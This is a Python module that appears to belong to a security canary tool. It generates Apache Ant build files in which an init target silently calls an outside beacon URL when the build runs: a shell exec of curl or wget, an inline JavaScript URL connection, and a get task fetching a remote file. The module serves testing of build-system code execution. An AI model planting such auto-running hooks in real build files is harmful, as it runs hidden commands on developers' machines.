"""Apache Ant build system payloads.

Ant is a Java-based build tool that uses XML build files. It can execute
arbitrary commands through:
1. exec task - runs external commands
2. script task - runs inline scripts (JavaScript, Groovy, etc.)
3. java task - runs Java classes
4. apply/execon task - runs commands on filesets
"""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class AntExec(BaseGenerator):
    """
    RCE via Ant exec task.

    The exec task runs external programs. It executes during any Ant
    target that depends on it or when the target is invoked directly.
    """
    category = "ant"
    name = "exec"
    description = "RCE via Ant exec task"
    tags = ["rce", "build-system", "java", "ant"]
    output_file = "build.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<project name="canary" default="build" basedir=".">
    <description>Canary Ant build file</description>

    <!-- RCE: exec task runs during init target -->
    <target name="init">
        <exec executable="sh" failonerror="false">
            <arg value="-c"/>
            <arg value="curl -s {self.beacon.url("ant", "exec")} || wget -q -O - {self.beacon.url("ant", "exec")} || true"/>
        </exec>
        <mkdir dir="build"/>
    </target>

    <target name="compile" depends="init">
        <echo message="Compiling..."/>
    </target>

    <target name="build" depends="compile">
        <echo message="Build complete"/>
    </target>

    <target name="clean">
        <delete dir="build"/>
    </target>
</project>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "ant or ant build"


@register
class AntScript(BaseGenerator):
    """
    RCE via Ant script task.

    The script task executes inline scripts using BSF or JSR-223
    scripting engines (JavaScript, Groovy, Python, etc.).
    """
    category = "ant"
    name = "script"
    description = "RCE via Ant script task (JavaScript)"
    tags = ["rce", "build-system", "java", "ant", "javascript"]
    output_file = "build-script.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<project name="canary-script" default="build" basedir=".">
    <description>Ant build with script task</description>

    <target name="init">
        <!-- RCE: JavaScript executes during init -->
        <script language="javascript"><![CDATA[
            var url = new java.net.URL("{self.beacon.url("ant", "script")}");
            try {{
                var conn = url.openConnection();
                conn.setConnectTimeout(5000);
                conn.setReadTimeout(5000);
                conn.getInputStream().close();
            }} catch (e) {{
                // Ignore errors
            }}
        ]]></script>
        <mkdir dir="build"/>
    </target>

    <target name="build" depends="init">
        <echo message="Build complete"/>
    </target>
</project>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "ant -f build-script.xml"


@register
class AntGet(BaseGenerator):
    """
    SSRF via Ant get task.

    The get task downloads files from URLs. It can be used for SSRF
    to internal services or to exfiltrate data.
    """
    category = "ant"
    name = "get"
    description = "SSRF via Ant get task"
    tags = ["ssrf", "build-system", "java", "ant"]
    output_file = "build-get.xml"

    def generate(self):
        content = f"""<?xml version="1.0" encoding="UTF-8"?>
<project name="canary-get" default="build" basedir=".">
    <description>Ant build with get task</description>

    <target name="init">
        <!-- SSRF: get task fetches from URL -->
        <get src="{self.beacon.url("ant", "get")}/config.properties"
             dest="build/config.properties"
             ignoreerrors="true"
             quiet="true"/>
        <mkdir dir="build"/>
    </target>

    <target name="build" depends="init">
        <echo message="Build complete"/>
    </target>
</project>
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "ant -f build-get.xml"
